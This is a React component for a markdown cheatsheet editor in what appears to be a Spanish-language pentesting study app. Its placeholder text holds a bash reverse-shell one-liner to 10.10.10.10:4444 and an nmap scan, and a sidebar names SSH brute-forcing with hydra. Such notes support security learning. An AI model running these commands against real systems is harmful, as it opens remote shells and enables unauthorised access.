"use client";

import React, { useState } from 'react';
import { Card, CardContent, CardHeader, CardTitle, CardDescription } from '@/components/ui/card';
import { Button } from '@/components/ui/button';
import { Textarea } from '@/components/ui/textarea';
import { useRoadmapStore } from '@/store/roadmap-store';
import { PenLine, Save, Download, Copy, Check, FileCode } from 'lucide-react';

export const CheatsheetEditor = () => {
  const { quickNotes, setQuickNotes } = useRoadmapStore();
  const [copied, setCopied] = useState(false);

  const handleExport = () => {
    const blob = new Blob([quickNotes], { type: 'text/markdown' });
    const url = URL.createObjectURL(blob);
    const a = document.createElement('a');
    a.href = url;
    a.download = 'personal-cheatsheet.md';
    a.click();
    URL.revokeObjectURL(url);
  };

  const handleCopy = () => {
    navigator.clipboard.writeText(quickNotes);
    setCopied(true);
    setTimeout(() => setCopied(false), 2000);
  };

  return (
    <div className="space-y-6">
      <div className="flex items-center justify-between px-2">
        <h3 className="text-xl font-bold text-white flex items-center gap-2">
          <PenLine className="w-5 h-5 text-[#00ff41]" />
          CHEATSHEET PERSONAL
        </h3>
        <div className="flex gap-2">
          <Button variant="outline" size="sm" className="h-8 border-white/5" onClick={handleCopy}>
            {copied ? <Check className="w-3.5 h-3.5 mr-2 text-[#00ff41]" /> : <Copy className="w-3.5 h-3.5 mr-2" />}
            {copied ? 'Copiado' : 'Copiar'}
          </Button>
          <Button variant="outline" size="sm" className="h-8 border-white/5" onClick={handleExport}>
            <Download className="w-3.5 h-3.5 mr-2" /> .MD
          </Button>
        </div>
      </div>

      <div className="grid grid-cols-1 md:grid-cols-3 gap-6">
        <div className="md:col-span-2 space-y-4">
          <Card className="bg-black/40 border-white/5 overflow-hidden border-2 border-[#00ff41]/10">
            <CardHeader className="bg-[#00ff41]/5 border-b border-[#00ff41]/10 py-3">
              <div className="flex items-center gap-2">
                <FileCode className="w-4 h-4 text-[#00ff41]" />
                <span className="text-[10px] font-mono text-[#00ff41] uppercase tracking-[0.2em]">Markdown Editor</span>
              </div>
            </CardHeader>
            <CardContent className="p-0">
              <Textarea 
                value={quickNotes}
                onChange={(e) => setQuickNotes(e.target.value)}
                placeholder="# Mis Comandos Favoritos\n\n## Reverse Shells\nbash -i >& /dev/tcp/10.10.10.10/4444 0>&1\n\n## Enumeración\nnmap -sCV -p- --min-rate 5000..."
                className="min-h-[600px] bg-transparent border-none focus-visible:ring-0 p-6 font-mono text-sm resize-none text-white/80"
              />
            </CardContent>
          </Card>
        </div>

        <div className="space-y-6">
          <Card className="bg-[#0a0a0f] border-white/5">
            <CardHeader>
              <CardTitle className="text-sm">Consejos Rápidos</CardTitle>
            </CardHeader>
            <CardContent className="text-xs text-white/40 space-y-4 font-mono leading-relaxed">
              <p>• Usa Markdown para estructurar tus comandos.</p>
              <p>• Los cambios se guardan automáticamente en tu navegador.</p>
              <p>• Puedes exportar el contenido como .md para subirlo a tu Obsidian o Notion.</p>
              <div className="pt-4 border-t border-white/5">
                <p className="text-[#00ff41]">Últimos snippets guardados:</p>
                <ul className="mt-2 space-y-2">
                  <li>- revshell linux bash</li>
                  <li>- nmap ports discovery</li>
                  <li>- hydra ssh brute</li>
                </ul>
              </div>
            </CardContent>
          </Card>

          <Card className="bg-[#00ff41]/5 border-[#00ff41]/20">
            <CardHeader>
              <CardTitle className="text-sm text-[#00ff41]">Estadísticas</CardTitle>
            </CardHeader>
            <CardContent>
              <div className="flex justify-between items-end">
                <div>
                  <p className="text-2xl font-bold text-white">{quickNotes.length}</p>
                  <p className="text-[10px] uppercase text-white/40 font-mono tracking-widest">Caracteres</p>
                </div>
                <div>
                  <p className="text-2xl font-bold text-white">{quickNotes.split(' ').filter(w => w.length > 0).length}</p>
                  <p className="text-[10px] uppercase text-white/40 font-mono tracking-widest">Palabras</p>
                </div>
              </div>
            </CardContent>
          </Card>
        </div>
      </div>
    </div>
  );
};
